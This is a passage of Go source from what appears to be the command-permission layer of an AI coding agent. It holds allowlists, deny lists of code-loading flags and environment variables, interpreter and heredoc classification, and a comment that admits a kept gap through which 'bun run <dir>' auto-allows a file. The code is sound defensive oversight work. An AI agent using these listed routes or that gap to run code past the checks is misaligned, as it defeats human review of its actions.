		if !developmentToolFlagEnv[key] {
			continue
		}
		if !pm.developmentToolArgsAllowed(name, splitShellFields(value)) {
			return false
		}
	}
	return true
}

// nodeOptionsBoolFlags, nodeOptionsSizeFlags and nodeUnhandledRejectionModes are
// the NODE_OPTIONS flags that only tune Node or V8 behaviour and cannot load
// code. Any other flag fails closed, including every code-loading flag: -r,
// --require, --import, --loader and --experimental-loader.
var nodeOptionsBoolFlags = map[string]bool{
	"--enable-source-maps": true, "--no-warnings": true, "--no-deprecation": true,
	"--trace-warnings": true, "--trace-deprecation": true,
}

var nodeOptionsSizeFlags = map[string]bool{
	"--max-old-space-size": true, "--max-semi-space-size": true, "--stack-size": true,
}

var nodeUnhandledRejectionModes = map[string]bool{
	"strict": true, "warn": true, "none": true, "throw": true, "warn-with-error-code": true,
}

// nodeOptionsAllowed reports whether every NODE_OPTIONS field is a known benign
// flag. Value-taking flags must be written --flag=value, since a separate value
// token is not a recognized flag and fails closed.
func nodeOptionsAllowed(fields []string) bool {
	for _, field := range fields {
		flag, value, hasValue := strings.Cut(field, "=")
		switch {
		case nodeOptionsBoolFlags[flag]:
			if hasValue {
				return false
			}
		case nodeOptionsSizeFlags[flag]:
			if !hasValue || !isAllDigits(value) {
				return false
			}
		case flag == "--unhandled-rejections":
			if !hasValue || !nodeUnhandledRejectionModes[value] {
				return false
			}
		default:
			return false
		}
	}
	return true
}

// matchSubcommandAllow returns true when the command matches an entry in
// bashSubcommandAllow at the longest possible token length (3 → 2 → 1).
// For `git`, leading global wrappers like `-C`, `--no-pager`, etc. are
// transparently stripped so `git --no-pager log` correctly maps to
// `git log`. "-c" wrappers are NOT stripped — they are evaluated by the LLM
// (read-only underlying subcommand → ALLOW, dangerous keys → DENY) and must
// not be auto-allowed via the code allowlist.
func matchSubcommandAllow(command, base, root string) bool {
	fields := splitShellFields(command)
	if len(fields) == 0 {
		return false
	}
	// Project-local package bins (`./node_modules/.bin/tsc`,
	// `web/node_modules/.bin/eslint`): reuse runnerSafeTools on the basename,
	// gated on workDir containment (see nodeModulesBinTool).
	if bin := nodeModulesBinTool(fields, base, root); bin != "" {
		return runnerSafeTools[bin]
	}
	// Package runner invoking an inert tool (e.g. `npx tsc`, `pnpm dlx prettier`).
	if runnerInvokedSafeTool(fields) {
		return true
	}
	// Any "-c" wrapper forces LLM evaluation, not code allowlist. This
	// satisfies "no whitelisting for git -c" — the LLM prompt knows a
	// read-only underlying subcommand is still read-only and will ALLOW it,
	// while dangerous keys are marked harmful via hasDangerousGitConfig.
	if fields[0] == "git" {
		for _, f := range fields {
			if f == "-c" || (len(f) > 2 && f[:2] == "-c") {
				return false
			}
		}
	}
	// Normalize `git` wrappers: `git -C /tmp --no-pager <sub> ...`
	// should match the subcommand-pinned allowlist as `git <sub>`.
	normalized := fields
	if fields[0] == "git" {
		if idx := gitSubcommandIndex(fields); idx != -1 {
			// Rebuild as ["git", subcommand, ...remaining args]
			n := make([]string, 0, len(fields)-idx+1)
			n = append(n, "git", fields[idx])
			n = append(n, fields[idx+1:]...)
			normalized = n
		}
	}
	// `git branch` both lists and mutates, so only the listing forms pass.
	if normalized[0] == "git" && len(normalized) >= 2 && normalized[1] == "branch" {
		return isReadOnlyGitBranchForm(normalized[2:])
	}
	// Three-word match (e.g. "docker compose ps").
	if len(normalized) >= 3 {
		key := normalized[0] + " " + normalized[1] + " " + normalized[2]
		if bashSubcommandAllow[key] {
			return true
		}
	}
	// Two-word match (e.g. "git status").
	if len(normalized) >= 2 {
		key := normalized[0] + " " + normalized[1]
		if bashSubcommandAllow[key] {
			// `bun run` / `vp run` guard: unlike `npm/pnpm/yarn run` (which
			// only execute a named package.json script), these also execute
			// an arbitrary file when given one. A path-like run target must
			// not auto-allow — drop to Ask so the interpreter verifier (or a
			// human) sees it.
			if (key == "bun run" || key == "vp run") && len(normalized) >= 3 && isPathLikeScript(normalized[2]) {
				return false
			}
			return true
		}
	}
	// `vpr` is standalone `vp run`: project tasks, same trust as `npm run` —
	// but a path-like target must not auto-allow (parity with the guard above).
	if normalized[0] == "vpr" && len(normalized) >= 2 && isPathLikeScript(normalized[1]) {
		return false
	}
	// Single-word match (e.g. "make", "tsc"). These accept any args.
	return bashSubcommandAllow[normalized[0]]
}

// runnerSafeTools are inert, project-trusted tools (type-checkers, linters,
// formatters, test runners) that are safe to auto-allow even when invoked
// through a package runner like `npx`/`bunx`/`pnpm dlx`. Same trust model as
// the bare-command entries in bashSubcommandAllow — the binary itself has no
// destructive effect; the runner only resolves/fetches the well-known package.
var runnerSafeTools = map[string]bool{
	"tsc":           true,
	"tsgo":          true,
	"eslint":        true,
	"prettier":      true,
	"biome":         true,
	"vitest":        true,
	"jest":          true,
	"stylelint":     true,
	"black":         true,
	"isort":         true,
	"gofumpt":       true,
	"rustfmt":       true,
	"golangci-lint": true,
	"staticcheck":   true,
	"shellcheck":    true,
	"shfmt":         true,
	"clang-format":  true,
	"oxlint":        true,
}

// formatterLinterTools are the explicit formatter, linter, and type-checker
// names whose arguments need a deterministic safety gate before the static
// allowlist can grant them. Test runners deliberately stay out of this set.
var formatterLinterTools = map[string]bool{
	"gofmt": true, "goimports": true, "gofumpt": true,
	"go fmt": true, "go vet": true,
	"cargo fmt": true, "cargo clippy": true, "rustfmt": true,
	"black": true, "isort": true, "ruff": true,
	"mypy": true, "basedpyright": true,
	"tsc": true, "tsgo": true, "eslint": true, "prettier": true,
	"biome": true, "stylelint": true, "oxlint": true,
	"golangci-lint": true, "staticcheck": true,
	"shellcheck": true, "shfmt": true, "clang-format": true,
	"terraform fmt": true,
}

// testRunnerTools keep their existing ordinary static allowances, but their
// escape hatches must fall through to the judge instead of executing an
// arbitrary helper or plugin under a test-shaped command.
var testRunnerTools = map[string]bool{
	"go test": true, "cargo test": true, "pytest": true,
	"vitest": true, "jest": true,
	"npm test": true, "pnpm test": true, "yarn test": true,
	"bun test": true, "vp test": true,
}

// developmentToolFlagEnv are environment variables whose values are parsed as
// extra tool flags of the development tool. GOFLAGS and NODE_OPTIONS are not
// listed: they are checked for every command (see developmentToolEnvAllowed).
// developmentToolCodeEnv always selects code or plugins.
var developmentToolFlagEnv = map[string]bool{
	"PYTEST_ADDOPTS": true,
	"RUSTFMT":        true,
}

// goCodeFlags are the go command flags that run an arbitrary program in place of
// the compiler, test binary or vet tool. The spelling is -flag; callers normalize
// a --flag spelling with goFlagSpelling first.
var goCodeFlags = map[string]bool{
	"-exec": true, "-toolexec": true, "-vettool": true,
}

var developmentToolCodeEnv = map[string]bool{
	"PYTEST_PLUGINS": true,
}

// formatterLinterDeniedFlags load or execute code, select an arbitrary package,
// or mutate the installed environment. They always fall through to the judge.
var formatterLinterDeniedFlags = map[string]bool{
	"--plugin": true, "--import-plugin": true, "--js-plugin": true,
	"--ts-plugin": true, "--custom-syntax": true, "--rulesdir": true,
	"--resolve-plugins-relative-to": true, "--require": true,
	"--loader": true, "--install-types": true, "-x": true,
}

// formatterLinterPathFlags name config, output, or cache paths. Their values
// must resolve inside the shared allowed roots before static approval is safe.
var formatterLinterPathFlags = map[string]bool{
	"--config": true, "--config-file": true, "--config-path": true,
	"--settings-path": true, "--settings-file": true, "--rcfile": true,
	"--config-basedir": true, "--output-file": true, "--out-file": true,
	"--outdir": true, "--out-dir": true, "--output-dir": true,
	"--cache-dir": true, "--cache-location": true, "--rootdir": true,
	"--junitxml": true, "--outputFile": true, "--coverageDirectory": true,
	"--cacheDirectory": true, "--confcutdir": true,
	"-c": true, "-o": true, "-C": true,
	"-coverprofile": true, "-cpuprofile": true, "-memprofile": true,
	"-modfile": true, "-overlay": true,
}

// runnerBooleanFlags are valueless flags that may appear between a package
// runner and the tool name (e.g. `npx -y tsc`). They are skipped during tool
// resolution. Any OTHER dashed token (especially value-taking flags like
// `-p`/`--package`, which can point the runner at an arbitrary package) makes
// the command non-auto-allowable, so resolution fails closed.
var runnerBooleanFlags = map[string]bool{
	"-y": true, "--yes": true, "--no-install": true,
	"-q": true, "--quiet": true, "--silent": true,
	"--no": true, "--bun": true,
}

// runnerInvokedSafeTool reports whether command is a package runner invoking a
// tool in runnerSafeTools (e.g. `npx tsc --noEmit`, `pnpm dlx prettier .`,
// `bunx eslint`). It strips the runner prefix and any leading boolean flags,
// then checks the first non-flag token against runnerSafeTools. Unknown dashed
// flags between the runner and the tool fail closed (returns false) so a
// `--package`-style override can never smuggle in an arbitrary package.
func runnerInvokedSafeTool(fields []string) bool {
	name, _, ok := runnerToolAndArgs(fields)
	return ok && runnerSafeTools[name]
}

// runnerToolAndArgs resolves the tool name and remaining arguments after a
// package runner. Unknown dashed flags fail closed so a --package-style
// override cannot smuggle in an arbitrary package.
func runnerToolAndArgs(fields []string) (string, []string, bool) {
	if len(fields) == 0 {
		return "", nil, false
	}
	idx := 0
	switch {
	case remoteRunners[fields[0]]: // npx, bunx, vpx
		idx = 1
	case len(fields) >= 2:
		two := fields[0] + " " + fields[1]
		switch two {
		case "pnpm dlx", "pnpm exec", "yarn dlx", "yarn exec", "bun x", "vp exec", "vp dlx":
			idx = 2
		}
	}
	if idx == 0 {
		return "", nil, false
	}
	for ; idx < len(fields); idx++ {
		f := fields[idx]
		if strings.HasPrefix(f, "-") {
			if runnerBooleanFlags[f] {
				continue
			}
			return "", nil, false // value-taking / unknown flag → fail closed
		}
		return f, fields[idx+1:], true
	}
	return "", nil, false
}

// isPathLikeScript reports whether a runner argument names a file path (rather
// than a manifest script name) — it contains a path separator, starts with ".",
// or has a known script extension.
// scriptFileExtensions are the JS/TS extensions treated as script files: the
// membership test below and bunEntrypoint's bare-name probe order share one list
// so a new extension cannot be added to only one.
var scriptFileExtensions = []string{".ts", ".tsx", ".js", ".jsx", ".mjs", ".cjs", ".mts", ".cts"}

func isPathLikeScript(arg string) bool {
	if strings.ContainsAny(arg, "/\\") || strings.HasPrefix(arg, ".") {
		return true
	}
	ext := strings.ToLower(filepath.Ext(arg))
	for _, e := range scriptFileExtensions {
		if e == ext {
			return true
		}
	}
	return false
}

// --- Interpreter-execution classification (2026-06-02 follow-up) -------------

// InterpreterExec describes a classified interpreter invocation (python file.py,
// python stdin redirection, a heredoc, an inline -e eval, or a remote runner like npx).
// It is produced deterministically in Go from the raw command; the LLM never
// decides classification, only effects.
type InterpreterExec struct {
	Language     string // python | ruby | javascript | perl
	Binary       string // python3, node, bun, npx, "pnpm dlx", ...
	SourceMode   string // heredoc | inline_eval | script_file | stdin_pipe | remote | unknown_source
	Entrypoint   string // resolved script path (script_file)
	EmbeddedBody string // heredoc / inline-eval source body
	Delimiter    string // heredoc delimiter
	Terminated   bool   // heredoc body was properly closed
	RemoteSpec   string // package spec for remote runners
	RawCommand   string
}

var interpreterLanguages = map[string]string{
	"python":  "python",
	"python3": "python",
	"python2": "python",
	"ruby":    "ruby",
	"node":    "javascript",
	"tsx":     "javascript",
	"bun":     "javascript",
	"deno":    "javascript",
	"perl":    "perl",
}

var remoteRunners = map[string]bool{
	"npx":  true,
	"bunx": true,
	"vpx":  true, // Vite+ package runner (`vpx tsc` ~ `npx tsc`)
}

// bunBuiltinSubcommands are `bun` subcommands that run no script file (test
// runner, package manager, bundler, scaffolding). Bun gives a built-in
// precedence over a package.json script or file of the same name. `exec` is
// deliberately absent: it runs a Bun Shell string, so it must not be waved
// through as a built-in.
var bunBuiltinSubcommands = map[string]bool{
	"test": true, "create": true, "init": true, "install": true, "add": true,
	"remove": true, "update": true, "upgrade": true, "pm": true, "plugin": true,
	"tool": true, "why": true, "build": true, "link": true, "x": true,
}

// bunScriptCandidates is the bare name itself followed by every script
// extension. It is built once: `bun <name>` runs on the permission hot path
// (every bash command).
var bunScriptCandidates = append([]string{""}, scriptFileExtensions...)

// bunValueFlags are bun flags that take the next argument as their value when
// not written as --flag=value. Their value is not the entry.
var bunValueFlags = map[string]bool{
	"--cwd": true, "--filter": true, "-F": true, "--env-file": true, "--config": true, "-c": true,
	"--preload": true, "-r": true, "--require": true, "--import": true, "--define": true, "-d": true,
	"--loader": true, "-l": true, "--tsconfig-override": true, "--conditions": true,
	"--main-fields": true, "--extension-order": true, "--port": true, "--origin": true,
	"--elide-lines": true, "--shell": true, "--console-depth": true, "--jsx-factory": true,
	"--jsx-fragment": true, "--jsx-import-source": true, "--jsx-runtime": true,
	"-e": true, "--eval": true, "-p": true, "--print": true,
}

// bunCodeFlags load a file as code before bun runs anything (bunfig.toml can
// declare preloads too), so their value is an entry even ahead of a built-in.
var bunCodeFlags = map[string]bool{
	"--preload": true, "-r": true, "--require": true, "--import": true, "--config": true, "-c": true,
}

// bunEntrypoint reports what a bun invocation (args excludes "bun") executes.
// runs=false: a built-in subcommand, a package.json script, or `bun run` with no
// entry; nothing on disk runs. Otherwise entry is the script file, "-" for
// stdin, or "" for a bare REPL. A bare (non-path-like) name is a file when a
// regular file exists under the bun working dir (workDir, moved by --cwd) as-is
// or with a bun script extension, because bun runs a file of that name
// (`bun foo` -> foo.ts, `bun job.sh` via Bun Shell). Otherwise the name is a
// package.json script. A relative entry is returned joined with --cwd so it
// resolves from workDir. An empty workDir cannot be checked, so the name stays a
// script file (fail closed). A --cwd outside workDir is treated the same way:
// bun would run another project's manifest script there, which this project's
// trust does not cover.
//
// shortcut: a directory name still counts as a package script, not an entry,
// although bun runs `<dir>/index.ts` (verified on 1.4.4), so `bun run <dir>` can
// auto-allow a file without a prompt. Kept by explicit user decision
// 2026-12-10; upgrade if that gap matters.
//
// Precedence note: bun orders built-in > package script > file/dir, but this
// probes files first, so a name that is both a script and a file asks. That
// over-asks (safe) instead of auto-allowing a file it guessed was a script.
// Do not "fix" it to auto-allow when both exist.
func bunEntrypoint(args []string, workDir string) (entry string, runs bool) {
	cwd, sawRun, testBuiltin, found := "", false, false, false
	resolve := func(e string) string {
		if cwd == "" || filepath.IsAbs(e) {
			return e
		}
		return filepath.Join(cwd, e)
	}
	for i := 0; i < len(args) && !found; i++ {
		a := args[i]
		switch {
		case a == "-":
			// After `bun test`, "-" is a test-file positional, not stdin.
			if !testBuiltin {
				entry, found = a, true
			}
		case strings.HasPrefix(a, "-"):
			name, val, hasEq := strings.Cut(a, "=")
			// Attached short code flag: `-r./x.ts` / `-c./x.ts`.
			if !hasEq && !strings.HasPrefix(name, "--") && len(name) > 2 && bunCodeFlags[name[:2]] {
				name, val, hasEq = name[:2], name[2:], true
			}
			if bunValueFlags[name] && !hasEq && i+1 < len(args) {
				i++
				val = args[i]
			}
			if name == "--cwd" {
				cwd = val
			}
			if bunCodeFlags[name] {
				if val == "" {
					return "", true
				}
				return resolve(val), true
			}
		case !sawRun && a == "run":
			sawRun = true
		case !sawRun && bunBuiltinSubcommands[a]:
			// A built-in runs no entrypoint of its own. `bun test` is the one
			// built-in that still loads --preload/-r/--require files as code
			// after the subcommand (verified on bun 1.4.4), so keep scanning for
			// a code flag; every other built-in rejects them (verified: `bun add
			// --preload` errors), and only test/run are auto-allowed by
			// two-word prefix, so returning here is safe.
			if a != "test" {
				return "", false
			}
			testBuiltin = true
		default:
			// After `bun test`, positionals are test files or name filters.
			if !testBuiltin {
				entry, found = a, true
			}
		}
	}
	if !found {
		if testBuiltin {
			return "", false
		}
		// `bun run` / `bun run --help` lists or describes scripts; bare `bun` is a REPL.
		return "", !sawRun
	}
	if entry == "-" {
		return entry, true
	}
	if isPathLikeScript(entry) || workDir == "" {
		return resolve(entry), true
	}
	dir := workDir
	if cwd != "" {
		if filepath.IsAbs(cwd) {
			dir = cwd
		} else {
			dir = filepath.Join(workDir, cwd)
		}
	}
	if !withinWorkDir(workDir, dir) {
		// An outside --cwd would run another project's manifest script; ask.
		return resolve(entry), true
	}
	for _, ext := range bunScriptCandidates {
		path := filepath.Join(dir, entry+ext)
		info, err := os.Stat(path)
		if err != nil {
			continue
		}
		if info.Mode().IsRegular() {
			return resolve(entry + ext), true
		}
	}
	return "", false
}

// withinWorkDir reports whether dir is workDir or below it, lexically. It keeps
// a `bun --cwd` escape from reading another project's manifest as trusted.
func withinWorkDir(workDir, dir string) bool {
	rel, err := filepath.Rel(workDir, dir)
	if err != nil {
		return false
	}
	return rel != ".." && !strings.HasPrefix(rel, ".."+string(filepath.Separator))
}

// denoBuiltinSubcommands are `deno` subcommands that are NOT script-file
// executions. Only "deno run" is a script runner and is handled via the
// script_file path.
var denoBuiltinSubcommands = map[string]bool{
	"test":        true,
	"compile":     true,
	"bundle":      true,
	"fmt":         true,
	"lint":        true,
	"doc":         true,
	"check":       true,
	"coverage":    true,
	"install":     true,
	"uninstall":   true,
	"cache":       true,
	"serve":       true,
	"task":        true,
	"completions": true,
	"info":        true,
	"jupyter":     true,
}

var heredocOpRe = regexp.MustCompile(`<<-?\s*(["']?)([A-Za-z_][A-Za-z0-9_]*)["']?`)

type heredocDoc struct {
	delim      string
	body       string
	quoted     bool
	terminated bool
}

// extractHeredocs scans a (possibly multi-line) command string for heredoc
// redirections (<<DELIM, <<-DELIM, <<'DELIM', <<"DELIM") and returns the command
// header with the heredoc operators removed plus the bodies in delimiter order.
// It is a bounded line-based pre-pass — not a full shell parser. Unterminated
// heredocs are returned with terminated=false so callers can fall back to Ask.
func extractHeredocs(command string) (header string, docs []heredocDoc) {
	lines := strings.Split(command, "\n")
	if len(lines) == 0 {
		return command, nil
	}
	type pending struct {
		delim     string
		quoted    bool
		stripTabs bool
	}
	// Find the first line carrying a heredoc operator — it need not be lines[0]
	// when the command starts with a leading `#` comment line.
	headerIdx := -1
	var pend []pending
	for i, line := range lines {
		matches := heredocOpRe.FindAllStringSubmatch(line, -1)
		if len(matches) == 0 {
			continue
		}
		headerIdx = i
		for _, m := range matches {
			pend = append(pend, pending{
				delim:     m[2],
				quoted:    m[1] != "",
				stripTabs: strings.HasPrefix(m[0], "<<-"),
			})
		}
		break
	}
	if headerIdx < 0 {
		// No heredoc operators: the line-split was only needed to collect
		// heredoc bodies. Return the full original command so multi-line
		// payloads (e.g. `python3 -c "<newline-laden body>"`) survive intact
		// instead of being truncated to their first line.
		return command, nil
	}
	header = strings.TrimSpace(heredocOpRe.ReplaceAllString(strings.Join(lines[:headerIdx+1], "\n"), ""))

	idx := headerIdx + 1
	for _, p := range pend {
		var body []string
		terminated := false
		for idx < len(lines) {
			line := lines[idx]
			idx++
			cmp := line
			if p.stripTabs {
				cmp = strings.TrimLeft(cmp, "\t")
			}
			if cmp == p.delim {
				terminated = true
				break
			}
			body = append(body, line)
		}
		docs = append(docs, heredocDoc{
			delim:      p.delim,
			body:       strings.Join(body, "\n"),
			quoted:     p.quoted,
			terminated: terminated,
		})
	}
	return header, docs
}

// hasModuleFlag reports whether args contains a "-m" flag, indicating a module
// invocation (e.g. python3 -m pytest) rather than a script file.
func hasModuleFlag(args []string) bool {
	for _, a := range args {
		if a == "-m" {
			return true
		}
	}
	return false
}

// firstNonFlagArg returns the first argument that is not a flag (does not start
// with "-"), or "" when none exists.
func firstNonFlagArg(args []string) string {
	for _, a := range args {
		if strings.HasPrefix(a, "-") {
			continue
		}
		return a
	}
	return ""
}

var inlineEvalFlags = map[string]bool{"-e": true, "--eval": true, "-c": true, "--command": true, "-p": true, "--print": true}

// inlineEvalCode extracts the inline source from an interpreter's eval flag
// (python -c, node/bun/deno -e/--eval, ruby/perl -e). Returns (code, true) when
// an eval flag is present, even if the code argument is missing.
func inlineEvalCode(args []string) (string, bool) {
	for i := 0; i < len(args); i++ {
		a := args[i]
		if inlineEvalFlags[a] {
			if i+1 < len(args) {
				return args[i+1], true
			}
			return "", true
		}
		// Joined short form, e.g. -e"code".
		for f := range inlineEvalFlags {
			if len(f) == 2 && len(a) > 2 && strings.HasPrefix(a, f) {
				return a[2:], true
			}
		}
	}
	return "", false
}

// classifyInterpreterExecution inspects a raw bash command and, when it is an
// interpreter invocation, returns a deterministic classification. It only
// classifies when the interpreter is the first command word (the common agent
// case); piped/embedded interpreters elsewhere fall through to the normal path.
// workDir is the session's project dir, used only to tell a bare `bun <name>`
// file from a package.json script (see bunEntrypoint).
func classifyInterpreterExecution(command, workDir string) (*InterpreterExec, bool) {
	header, docs := extractHeredocs(command)
	cmds, err := parseShellCommandLine(header)
	if err != nil || len(cmds) == 0 {
		return nil, false
	}
	words := cmds[0].cmdWords
	if len(words) == 0 {
		return nil, false
	}
	bin := filepath.Base(words[0]) // handle /usr/bin/python3
	args := words[1:]

	// Two-word remote runners: "pnpm dlx", "bun x".
	if len(words) >= 2 {
		two := bin + " " + words[1]
		if two == "pnpm dlx" || two == "bun x" {
			spec := ""
			if len(words) >= 3 {
				spec = firstNonFlagArg(words[2:])
			}
			return &InterpreterExec{Language: "javascript", Binary: two, SourceMode: "remote", RemoteSpec: spec, RawCommand: command}, true
		}
	}

	if remoteRunners[bin] {
		return &InterpreterExec{Language: "javascript", Binary: bin, SourceMode: "remote", RemoteSpec: firstNonFlagArg(args), RawCommand: command}, true
	}

	lang, ok := interpreterLanguages[bin]
	if !ok {
		return nil, false
	}
	ie := &InterpreterExec{Language: lang, Binary: bin, RawCommand: command}

	// Heredoc body attached.
	if len(docs) > 0 {
		var bodies []string
		terminated := true
		for _, d := range docs {
			bodies = append(bodies, d.body)
			if !d.terminated {
				terminated = false
			}
		}
		ie.SourceMode = "heredoc"
		ie.EmbeddedBody = strings.Join(bodies, "\n")
		ie.Delimiter = docs[0].delim
		ie.Terminated = terminated
		return ie, true
	}

	// Inline eval flag (node -e, python -c, ...).
	if code, found := inlineEvalCode(args); found {
		ie.SourceMode = "inline_eval"
		ie.EmbeddedBody = code
		ie.Terminated = true
		return ie, true
	}

	// `bun run x.ts` / `deno run x.ts` — the file follows the run subcommand.
	// Bun is fully handled by bunEntrypoint below; only deno still needs the
	// post-`run` view here.
	rest := args
	if bin == "deno" && len(rest) > 0 && rest[0] == "run" {
		rest = rest[1:]
	}
	// Deno built-in subcommands (test, fmt, ...) are not script file executions.
	if bin == "deno" && len(args) > 0 && denoBuiltinSubcommands[args[0]] {
		return nil, false
	}

	entry := ""
	if bin == "bun" {
		e, runs := bunEntrypoint(args, workDir)
		if !runs {
			return nil, false
		}
		entry = e
	} else if !hasModuleFlag(rest) {
		// `-m module` runs a Python/Ruby/etc. module by name, not a script file on disk.
		entry = firstNonFlagArg(rest)
	}
	if entry != "" && entry != "-" {
		ie.SourceMode = "script_file"
		ie.Entrypoint = entry
		return ie, true
	}

	if len(cmds[0].stdinRedirections) > 0 {
		if input := cmds[0].stdinRedirections[0]; input != "" && input != "-" && input != "/dev/stdin" {
			ie.SourceMode = "stdin_pipe"
			ie.Entrypoint = input
			return ie, true
		}
	}

	// Bare interpreter / REPL / `python -` stdin — no analyzable source.
	ie.SourceMode = "unknown_source"
	return ie, true
}

func extractDomainFromURL(rawURL string) string {
	parsed, err := url.Parse(rawURL)
	if err != nil {
		return ""
	}
	hostname := parsed.Hostname()
	if hostname == "" {
		hostname = parsed.Host
	}
	return hostname
}

// isLocalhostDomain reports whether a hostname refers to the local machine
// (localhost, 127.x.x.x, ::1, or any [::1]-style bracket form). Like
// isLoopbackHost it parses the address instead of prefix-matching, because it
// gates auto-ALLOWs.
func isLocalhostDomain(host string) bool {
	// Strip brackets from IPv6 literals.
	h := strings.TrimPrefix(strings.TrimSuffix(host, "]"), "[")
	return isLoopbackHost(h)
}

// matchPathPattern matches a path against a glob pattern that may contain
// "**" (recursive wildcard, matches zero or more path segments) and "*"
// (single-segment wildcard, does not match "/"). Standard filepath.Match
// patterns like "?" are also supported.
func matchPathPattern(pattern, path string) bool {
	// Normalise to forward slashes, but do NOT filepath.Clean the pattern —
	// "**" is not a real filesystem element and Clean would interpret it as a
	// literal directory name.
	pattern = filepath.ToSlash(pattern)
	cleanPath := filepath.ToSlash(filepath.Clean(path))

	// Split into segments so we can handle "**" correctly.
	patSegs := strings.Split(pattern, "/")
	pathSegs := strings.Split(cleanPath, "/")

	return matchPathSegments(patSegs, pathSegs)
}

// matchPathSegments recursively matches path segments against pattern segments,
// supporting "**" as a recursive wildcard (matches zero or more segments).
func matchPathSegments(pattern, path []string) bool {
	// If both are empty, it's a match.
	if len(pattern) == 0 && len(path) == 0 {
		return true
	}

	// If pattern is empty but path isn't, no match.
	if len(pattern) == 0 {
		return false
	}

	// Handle "**" at current position
	if pattern[0] == "**" {
		// Try matching zero or more path segments against the rest of the pattern.
		// Try zero first, then one, two, etc.
		for i := 0; i <= len(path); i++ {
			if matchPathSegments(pattern[1:], path[i:]) {
				return true
			}
		}
		return false
	}

	// If path is empty but pattern isn't (and we didn't match ** above), no match.
	if len(path) == 0 {
		return false
	}

	// Match current segment with filepath.Match (handles *, ?, [a-z], etc.)
	matched, err := filepath.Match(pattern[0], path[0])
	if err != nil || !matched {
		return false
	}

	// Recurse to the next segment
	return matchPathSegments(pattern[1:], path[1:])
}

func matchPattern(pattern, name string) bool {
	if pattern == "*" {
		return true
	}
	if !strings.Contains(pattern, "*") {
		return pattern == name
	}
	parts := strings.SplitN(pattern, "*", 2)
	if len(parts) == 2 {
		if parts[1] == "" {
			return strings.HasPrefix(name, parts[0])
		}
		if parts[0] == "" {
			return strings.HasSuffix(name, parts[1])
		}
		return strings.HasPrefix(name, parts[0]) && strings.HasSuffix(name, parts[1])
	}
	return false
}

func (pm *PermissionManager) SetRule(toolName string, level PermissionLevel) {
	if !validPermissionLevel(level) {
		return
	}
	// Never allow setting bash tool to allow — this would auto-approve all
	// bash commands, including harmful operations like git revert/stash.
	if toolName == "bash" && level == PermissionAllow {
		return
	}
	if strings.Contains(toolName, "*") {
		pm.patterns.mutate(func(s []patternRule) []patternRule {
			return append(s, patternRule{pattern: toolName, level: level})
		})
	} else {
		pm.rules.mutate(func(m map[string]PermissionLevel) { m[toolName] = level })
	}
}

// SetUserConfirmedRule marks a tool rule as having been explicitly confirmed
// by the user (e.g. via "always allow this tool"). User-confirmed allows
// bypass the out-of-scope and sensitive-path gates so the user isn't
// prompted repeatedly for the same permitted tool. Default allow rules
// (from NewPermissionManager) do NOT set this flag.
func (pm *PermissionManager) SetUserConfirmedRule(toolName string, level PermissionLevel) {
	pm.SetRule(toolName, level)
	if level == PermissionAllow && !strings.Contains(toolName, "*") {
		pm.userConfirmedRules.mutate(func(m map[string]bool) { m[toolName] = true })
	}
}

// IsUserConfirmedRule returns true if the tool was explicitly allowed by the
// user (as opposed to a default allow rule). Used by Decide() to decide
// whether to bypass out-of-scope / sensitive-path gates.
func (pm *PermissionManager) IsUserConfirmedRule(toolName string) bool {
	return pm.userConfirmedRules.load()[toolName]
}

func (pm *PermissionManager) SetPathRule(toolName, pattern string, level PermissionLevel) {
	if toolName == "" || pattern == "" || !validPermissionLevel(level) {
		return
	}
	// Copy the inner slice: the clone shares its backing array with the version a
	// live reader may still be ranging over, so an in-place append would mutate
	// a snapshot that is supposed to be immutable.
	pm.pathPatterns.mutate(func(m map[string][]pathPatternEntry) {
		entries := append([]pathPatternEntry(nil), m[toolName]...)
		m[toolName] = append(entries, pathPatternEntry{pattern: pattern, level: level})
	})
}

// CheckPathPatterns returns the first matching permission level from path-based
// rules for the given tool and target path, or empty string if no rule matches.
func (pm *PermissionManager) CheckPathPatterns(toolName, targetPath string) PermissionLevel {
	entries, ok := pm.pathPatterns.get(toolName)
	if !ok {
		return ""
	}
	for _, entry := range entries {
		if matchPathPattern(entry.pattern, targetPath) {
			return entry.level
		}
	}
	// Also check wildcard tool entries (e.g., "mcp_*" → matches any MCP tool)
	for pattern, entries := range pm.pathPatterns.load() {
		if matchPattern(pattern, toolName) {
			for _, entry := range entries {
				if matchPathPattern(entry.pattern, targetPath) {
					return entry.level
				}
			}
		}
	}
	return ""
}

// ValidateBashPrefixRule reports whether a user-supplied bash prefix rule can
// be stored at all. SetBashPrefixRule silently DISCARDS an invalid rule (it has
// no return value and predates the HTTP surfaces), which turns a rejected write
// into an apparent success — the caller sees 200 and the rule is simply absent.
// Every write path that can be handed user input MUST validate first with this
// helper so the rejection is reported instead of swallowed.
func ValidateBashPrefixRule(prefix string, level PermissionLevel) error {
	trimmed := strings.TrimSpace(prefix)
	if trimmed == "" {
		return errors.New("bash prefix rule must not be empty")
	}
	if !validPermissionLevel(level) {
		return fmt.Errorf("level must be allow, ask, or deny (got %q)", level)
	}
	if strings.HasPrefix(trimmed, bashInRootPersistPrefix) {
		return fmt.Errorf("prefix %q is reserved for internal in-root rules", bashInRootPersistPrefix)
	}
	// Reject always-allow for the bare git prefix — it would auto-approve every
	// git subcommand, including harmful ones like revert and stash.
	if trimmed == "git" && level == PermissionAllow {
		return errors.New(`"git" cannot be always-allowed: use a two-word rule such as "git status"`)
	}
	return nil
}

// bashPrefixSnapshot returns the current rule map. The map behind the pointer
// is treated as immutable: writers never mutate it in place, they swap a fresh
// copy (mutateBashPrefixes), so a caller may hold or range over the returned map
// for as long as it likes. A nil result means "no rules yet" (a zero-value
// PermissionManager) and is safe to read.
func (pm *PermissionManager) bashPrefixSnapshot() map[string]PermissionLevel {
	return pm.bashPrefixes.load()
}

// mutateBashPrefixes clones the current rules, applies fn to the clone and
// publishes it. Writers are serialised by bashPrefixMu so two concurrent
// writers cannot lose each other's change; readers are lock-free, so a fn that
// itself reads a snapshot cannot deadlock.
func (pm *PermissionManager) mutateBashPrefixes(fn func(rules map[string]PermissionLevel)) {
	pm.bashPrefixes.mutate(fn)
}

// RunWithTemporaryUserAllow installs a user-confirmed allow for tool, runs fn,
// then restores the previous state. The auto-permission judge uses it to
// execute an approved call with the gates a human "always allow" would have
// lifted (out-of-scope paths, sensitive paths).
//
// Each transition is a single atomic mutate, so a reader never observes a
// half-applied state. Overlapping calls for the SAME tool (parallel tool calls
// the judge approved) share one saved state: the first installs the allow, the
// last restores it. tempAllowMu covers only that bookkeeping, never fn, so no
// permission decision waits on a tool call. A settings/TUI write to the same
